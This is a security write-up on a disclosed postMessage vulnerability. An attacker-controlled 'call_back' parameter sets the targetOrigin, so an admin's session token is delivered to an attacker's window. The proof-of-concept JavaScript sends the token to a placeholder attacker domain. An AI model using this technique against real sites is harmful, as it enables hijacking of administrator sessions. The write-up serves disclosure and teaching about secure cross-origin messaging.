# How We Got Admin Tokens via Insecure PostMessage

We’ve all heard it before — *“client-side validation and authentication don’t count.”* If you want real security, it has to be on the server.

That’s true in many cases (emphasis on many), but not always. As I’ll show later, some types of validation actually depend entirely on the client.

Here’s a quick breakdown of what I mean by client in the context of a web application:

![Diagram](https://raw.githubusercontent.com/proflamyt/300days-of-hacking/refs/heads/main/Topic64/WriteUp/ola.svg)


What we refer to as the **server-side** (or backend) is usually a black box — it handles logic, data processing, and serving responses for the web app.

Also, what can be considered as **client-side** in our scenario refers to the code that runs in the browser — typically HTML, CSS, and JavaScript — responsible for rendering, interaction, and the user interface. That’s the part users directly interact with.

It’s worth noting that architecture can vary. In some setups, a proxy may be in a position to be referred to  as the client depending on the situation. But in our case, when we say client, we’re strictly talking about the code running inside the browser.


## Client-Side Validation (Why It Matters)

Let’s start with one of the basics of browser security — the **Same Origin Policy (SOP)**. One of the browser’s main jobs is to protect *you*, the user, and your system from the wild west of the internet.  

Without those protections, imagine visiting some random site like `example.com` and it could just read files from your computer or peek into other tabs you have open. Maybe one of those tabs has a private chat or sensitive info. That would be a total nightmare, right?  

That’s exactly why SOP exists. It’s basically a rule that says: a website can’t freely *read* data from another website that has a *different origin*. (It can still link to it, embed it, or submit a form to it — it just can’t read what comes back.)  

In this context, **“origin”** is very specific — it includes the **protocol**, **host**, and **port**. So, if any of those don’t match, they’re considered different origins. This is why your Facebook tab has no idea what you’re reading or typing on X (Twitter), even though both are open in the same browser.  

That’s the Same Origin Policy doing its job. It keeps websites in their own little box and stops them from reading places they shouldn’t — like other sites you’re logged into.

Your local files are protected by a separate layer. Your browser can technically open local files using something like the `file://` protocol (for example, `file:///etc/hosts`). But when you visit a site like `https://evil[.]com`, it can’t reach into your local files — even if both are open at the same time. The browser simply does not let a web page load `file://` resources, and the sandbox described below backs that up.

On top of SOP, Chrome runs web content inside a tightly controlled **sandbox**, with each *site* in its own **renderer process** (Site Isolation). This sandbox stops the page from directly touching your files or any sensitive system resources. Whenever a page needs to access something local — like a file or the network — it has to ask Chrome’s trusted **browser process** using **Inter-Process Communication (IPC)**. In short, even if a site tries to break out, it’s stuck talking through Chrome’s security gate.

<img width="1166" height="542" alt="image" src="https://github.com/user-attachments/assets/4215f715-ec6f-4760-9de8-2f3073b981ae" />



## Communicating Across Origins and Domains

The Same Origin Policy is pretty awesome as it’s one of the main things keeping attackers from messing with our data or stealing info between sites. But there’s a catch: while SOP keeps us safe, it also makes it harder for different sites to talk to each other when they actually *need* to.

Pretty soon, web developers and users realized that for the internet to feel seamless, websites sometimes need a way to share resources or send messages across domains. A common example is **signing in across different sites** — say you’re logged into Website A, and Website B needs to confirm that without asking you to log in again.

To make that possible (and still keep things secure), browsers introduced controlled ways for cross-domain communication, mainly through:

- **CORS (Cross-Origin Resource Sharing)**
- **PostMessage API**

In this writeup, we’ll be focusing on the **PostMessage** part and how it was used insecurely.


### Posting Messages

The **PostMessage** API lets one window hand a message to another window it holds a reference to — a popup it opened, the page that opened it (`window.opener`), or an iframe. It is not a broadcast: the message goes to that one window. What the sender chooses is *which origin that window is allowed to be* when the message arrives. It can name one origin, or say `"*"`, which means “deliver this no matter what site is loaded in that window”. On the other end, the receiving page can accept messages from *anyone* or only from a specific origin.

But here’s the catch — delivering to *whatever happens to be there* isn’t always a great idea. In practice, a site should only send messages to a **specific, trusted origin**. The same goes for receiving messages: blindly accepting data from any random source is risky, especially if you’re going to use that data in your page(DOM) or UI (innerHTML). That’s how things can get messy (and sometimes, exploitable).

### Origin A sending a message to Origin B

The model for sending and receiving messages with `postMessage` is pretty simple:  
- **Origin A** sends a message by calling `postMessage()` on the *target window* (`targetWindow.postMessage(message, targetOrigin)`).  
- **Origin B** listens for it with the `message` event (`window.onmessage`).  

The second argument, `targetOrigin`, is not an address the message travels to. It is a check: the browser only delivers the message if the target window currently has that origin.

When the message is received, the `onmessage` callback gets an **event object** that includes:  
- `data` → the actual content being sent, and  
- `origin` → the origin (protocol, host and port) of whoever sent the message.
- `source` → a reference to the window that sent it
- `ports` → `MessagePort` objects sent along with the message, if any

  https://developer.mozilla.org/en-US/docs/Web/API/Window/message_event

Here’s a simple example:

```js
// ---- Origin A (sender) ----
const popup = window.open("https://example-b.com", "_blank");

// The popup needs time to load. If we post right away, the popup is still
// blank, its origin does not match, and the message is silently dropped.
// So Origin B first tells us it is ready, then we send our request.
window.addEventListener("message", (event) => {
  if (event.origin !== "https://example-b.com") return;

  if (event.data.ready) {
    popup.postMessage({ action: "getAdminToken" }, "https://example-b.com");
  }
});
```

```js
// ---- Origin B (receiver) ----
// Tell the page that opened us that we are loaded
window.opener.postMessage({ ready: true }, "https://example-a.com");

window.addEventListener("message", (event) => {
  // checking who sent the message
  if (event.origin !== "https://example-a.com") return;

  console.log("Message received:", event.data);
  // respond if needed
  event.source.postMessage({ token: "admin-123" }, event.origin);
});
```

### Vulnerability Discovered

A coworker spotted a weird feature in a common web app: when you click **“Login as Admin”**, a popup briefly appears, shows that authentication failed, and sends the user that wants to authenticate as the admin to a login page that asks for a username and password. We wondered — how was the site trying to authenticate in the first place?

Digging through the frontend code, we found the code that opens the popup and discovered it waits for a postmessage `message` event. Once it receives a message, the code checks that `event.origin` matches the origin it opened (good — that prevents blindly accepting any postMessage broadcast). If the origin matches, it takes the `data` from the message and uses that data to set the user session.


<img width="1320" height="169" alt="image" src="https://github.com/user-attachments/assets/0400040f-27ee-4bb2-a4ce-520022b4914a" />


So — is this exploitable?

The receiver here already does the right thing: it checks `event.origin`. So the forged-message angle — sending our own message *into* the main site — was a dead end, because we could not make our page claim the expected origin. The interesting direction turned out to be the opposite one: the data the trusted subdomain *sends out*.

We dug into the second origin — the one the popup was supposed to talk to — and found that the popup loads a page on a subdomain which immediately runs a small script that posts a token and username back to the opener.


    /get-active-user-session?call_back=https://example.com

    
```html
<script>
  window.opener.postMessage(
    { user: "admin", token: "abc123" },
    "https://example.com" 
  );
  window.close();
</script>
```

This second subdomain uses cookie-based authentication, so if a user is already logged in, the popup just loads their info (embedding their username and token in the JavaScript) using their existing session cookie, and sends it straight back to the main site.  

Basically, if an admin is already logged in on that subdomain, the main site can grab the token it sends and treat the admin as logged in there too. No extra login needed — smooth and clever, right?

There’s a big problem, however. The second argument to `postMessage` — the `targetOrigin` that decides which origin is allowed to receive the message — is read directly from the page URL, from the `call_back` query parameter. That argument is the *only* thing restricting who gets the token. Because it is attacker-controllable, the check is effectively disabled: set `call_back` to your own origin and the browser will happily deliver the admin’s token to a window you control.

### Our Attack (POC)

We picked an attack path that’s annoyingly simple in practice. The idea: get a victim who’s already logged in as an **admin** on the trusted subdomain (so they have a valid session cookie), then get them to open an attacker-controlled page. That page opens the vulnerable endpoint as a popup with `call_back` set to the attacker’s own origin, so the token that would normally go back to the main site is delivered to the attacker instead.  

So the flow looked like this:

1. Lure an admin (already logged into the trusted subdomain) to an **attacker-controlled page**.  
2. That page opens the vulnerable endpoint as a popup, with the `call_back` parameter pointing at the attacker’s origin.  
3. The vulnerable page runs in the admin’s authenticated context, reads its token, and calls `postMessage` with the attacker origin as `targetOrigin` — so the browser delivers the message to the attacker’s page (the opener).  
4. The attacker page listens for the `message` event and reads the admin’s username and token.

Note the direction: the attacker never sends a message *into* the site (its `event.origin` check blocks that). The attacker only *receives* a message the site sends out, because the site let the attacker choose the recipient.

POC — served from the attacker’s origin:
```js
window.addEventListener("message", function (e) {
  // only act on messages from the trusted subdomain
  if (e.origin === "https://sub.vulnerable-site.com") {
    alert(e.data.user);
    alert(e.data.token);
  }
});

window.open(
  "https://sub.vulnerable-site.com/get-active-user-session" +
  "?call_back=" + encodeURIComponent("https://attacker-controlled-domain.com")
);
```

(The listener is registered before the popup is opened so no message is missed. In a real page `window.open` must be triggered by a user action, e.g. a button click, or the browser’s popup blocker stops it.)

In short: the site let the admin’s browser choose *us* as the recipient of its own token, through the `call_back` query parameter.




Ps: We disclosed this to our affected clients, the vendor was contacted and a patch was issued. The fix you may ask?
<img width="1000" height="162" alt="image" src="https://github.com/user-attachments/assets/0bc68afe-1ce3-435e-80d3-91e3605f76ff" />





